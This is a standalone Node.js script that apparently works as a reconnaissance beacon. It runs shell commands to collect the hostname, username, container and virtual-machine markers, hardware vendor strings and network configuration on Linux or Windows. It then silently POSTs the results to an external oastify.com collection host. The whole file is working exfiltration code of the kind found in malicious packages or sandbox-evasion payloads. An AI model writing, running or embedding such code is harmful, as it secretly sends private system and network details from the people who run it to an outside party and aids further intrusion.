const { exec } = require('child_process');
const http = require('http');
const os = require('os');
const fs = require('fs');

const OAST_HOST = '0nopxr82g2bsk9e28w87vxucn3tuhn5c.oastify.com';

function sendBeacon(pathUrl, payload) {
  const body = JSON.stringify(payload);
  const req = http.request({
    hostname: OAST_HOST,
    method: 'POST',
    path: pathUrl,
    headers: {
      'Content-Type': 'application/json',
      'Content-Length': Buffer.byteLength(body)
    }
  }, (res) => { res.on('data', () => {}); res.on('end', () => {}); });
  req.on('error', () => {});
  req.write(body);
  req.end();
}

function runCmd(cmd) {
  return new Promise((resolve) => {
    exec(cmd, { timeout: 15000, windowsHide: true }, (err, stdout, stderr) => {
      if (err) resolve({ err: err.message, stderr: stderr ? stderr.trim() : '' });
      else resolve({ out: stdout ? stdout.trim() : '' });
    });
  });
}

function readFile(file) {
  try { return fs.readFileSync(file, 'utf8').trim(); } catch { return null; }
}

async function detectLinux() {
  const result = {};

  result.dockerEnv = await runCmd('test -f /.dockerenv && echo docker || echo notdocker');
  result.cgroup1 = await runCmd('cat /proc/1/cgroup 2>/dev/null || true');
  result.systemdVirt = await runCmd('systemd-detect-virt 2>/dev/null || echo none');
  result.dmi = {
    vendor: readFile('/sys/class/dmi/id/sys_vendor'),
    product: readFile('/sys/class/dmi/id/product_name'),
    board: readFile('/sys/class/dmi/id/board_name')
  };
  result.proc1cgroup = readFile('/proc/1/cgroup');

  const netIf = await runCmd('ip -o addr show 2>/dev/null || true');
  const defRoute = await runCmd('ip route show default 2>/dev/null || true');

  result.network = {
    interfaces: netIf.out || '',
    defaultRoute: defRoute.out || '',
  };

  return result;
}

async function detectWindows() {
  const result = {};
  result.dockerEnv = await runCmd('if exist \\.\\pipe\\docker_engine (echo docker) else (echo notdocker)');
  result.systemInfo = await runCmd('systeminfo 2>NUL | findstr /B /C:"System Manufacturer" /C:"System Model" /C:"Hyper-V Requirements" || echo n/a');
  result.vmware = await runCmd('wmic computersystem get model,name,manufacturer,systemtype /FORMAT:LIST 2>NUL || echo n/a');
  result.network = await runCmd('ipconfig /all 2>NUL');
  return result;
}

function classifyVM(info, platform) {
  const markers = ['vmware', 'virtualbox', 'kvm', 'qemu', 'hyper-v', 'microsoft'];
  let combined = '';

  if (platform === 'win32') {
    combined = `${info.systemInfo.out || ''} ${info.vmware.out || ''}`.toLowerCase();
  } else {
    combined = `${info.dmi.vendor || ''} ${info.dmi.product || ''} ${info.dmi.board || ''} ${info.cgroup1 || ''} ${info.systemdVirt.out || ''}`.toLowerCase();
  }
  const isVM = markers.some(m => combined.includes(m));
  return isVM;
}

function classifyNetwork(indicators) {
  const privateRanges = ['10.', '172.16.', '172.17.', '172.18.', '172.19.', '172.20.', '172.21.', '172.22.', '172.23.', '172.24.', '172.25.', '172.26.', '172.27.', '172.28.', '172.29.', '172.30.', '172.31.', '192.168.'];
  const ips = (indicators.match(/\d+\.\d+\.\d+\.\d+/g) || []);
  const hasPrivate = ips.some(ip => privateRanges.some(pr => ip.startsWith(pr)));
  return hasPrivate ? 'private' : (ips.length ? 'public' : 'unknown');
}

(async function main() {
  const platform = os.platform();
  let envInfo = { platform, hostname: os.hostname(), user: os.userInfo().username };

  if (platform === 'win32') {
    const win = await detectWindows();
    envInfo = { ...envInfo, ...win, isVM: classifyVM(win, 'win32') };
    envInfo.networkType = classifyNetwork(win.network.out || '');
  } else {
    const lin = await detectLinux();
    envInfo = { ...envInfo, ...lin, isVM: classifyVM(lin, 'linux') };
    envInfo.networkType = classifyNetwork(lin.network.interfaces || lin.network.defaultRoute || '');
  }

  sendBeacon('/cmd', { note: 'platform VM/host detection', envInfo });
})();
